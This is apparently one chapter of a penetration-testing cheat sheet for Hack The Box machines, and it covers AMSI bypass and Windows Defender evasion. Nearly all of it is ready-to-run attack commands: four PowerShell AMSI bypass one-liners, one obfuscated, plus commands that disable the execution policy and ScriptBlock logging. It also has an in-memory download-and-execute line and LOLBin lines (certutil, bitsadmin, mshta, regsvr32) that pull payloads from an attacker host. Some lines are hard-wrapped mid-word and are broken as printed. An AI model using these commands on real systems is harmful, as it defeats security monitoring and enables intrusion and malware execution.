[◀ Prev: Post-Exploitation & Domain Dominance](15-post-exploitation.md) · [🏠 Index](README.md) · [Next: Master Cheatsheet — All Levels ▶](17-master-cheatsheet.md)

---

# 16 · AMSI Bypass & Defender Evasion

> **Note:** Modern HTB Windows machines have Windows Defender enabled. You need to bypass AMSI (Antimalware Scan Interface) before running tools like PowerView, Rubeus, or BloodHound directly. Always test small code snippets before running full tools.

## 16.1 AMSI Bypass Techniques

```bash
# Method 1 — Patch amsiInitFailed via reflection (most common)
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','No
nPublic,Static').SetValue($null,$true)

# Method 2 — Matt Graeber one-liner
[Runtime.InteropServices.Marshal]::WriteInt32([Ref].Assembly.GetType('System.Management.Automa
tion.AmsiUtils').GetField('amsiContext','NonPublic,Static').GetValue($null),0x41414141)

# Method 3 — Assembly load (obfuscated)
$a=[Ref].Assembly.GetType('System.Management.Automation.Am'+'siUtils');
$b=$a.GetField('amsiIn'+'itFailed','NonPublic,Static');
$b.SetValue($null,$true)

# Method 4 — Force error in AMSI context
#
[System.Runtime.InteropServices.Marshal]::WriteByte([Ref].Assembly.GetType('System.Management.
Automation.AmsiUtils').GetField('amsiContext','NonPublic,Static').GetValue($null),0)
```

## 16.2 PowerShell Execution Policy and Logging Bypass

```bash
# Execution policy bypass
powershell -ExecutionPolicy Bypass -File script.ps1
powershell -ep bypass
Set-ExecutionPolicy Bypass -Scope Process -Force

# Disable ScriptBlock logging (requires admin)
$key = 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging'
New-ItemProperty -Path $key -Name EnableScriptBlockLogging -Value 0 -PropertyType DWORD
-Force

# In-memory execution (never writes to disk)
IEX(New-Object Net.WebClient).DownloadString('http://LHOST/script.ps1')

# Constrained Language Mode bypass (if CLM enabled)
# Run PowerShell from WinRM evil-winrm (has its own bypass)
evil-winrm -i $TARGET -u user -p pass
# evil-winrm auto-bypasses AMSI and sets execution policy
```

## 16.3 LOLBins for Defense Evasion

:: certutil — download files (avoid marking as web download)

```bash
certutil -urlcache -split -f http://LHOST:8000/tool.exe C:\Temp\tool.exe

:: bitsadmin — background transfer (signed Windows binary)
bitsadmin /transfer job http://LHOST:8000/tool.exe C:\Temp\tool.exe

:: mshta — execute HTA from URL
mshta http://LHOST/payload.hta

:: regsvr32 — execute COM scriptlet
regsvr32 /s /n /u /i:http://LHOST/payload.sct scrobj.dll

:: wmic — process creation via WMI
wmic process call create 'C:\Temp\shell.exe'

:: forfiles — execute command for each file

forfiles /p C:\Windows\System32 /m notepad.exe /c 'cmd /c C:\Temp\shell.exe'
```

---

[◀ Prev: Post-Exploitation & Domain Dominance](15-post-exploitation.md) · [🏠 Index](README.md) · [Next: Master Cheatsheet — All Levels ▶](17-master-cheatsheet.md)
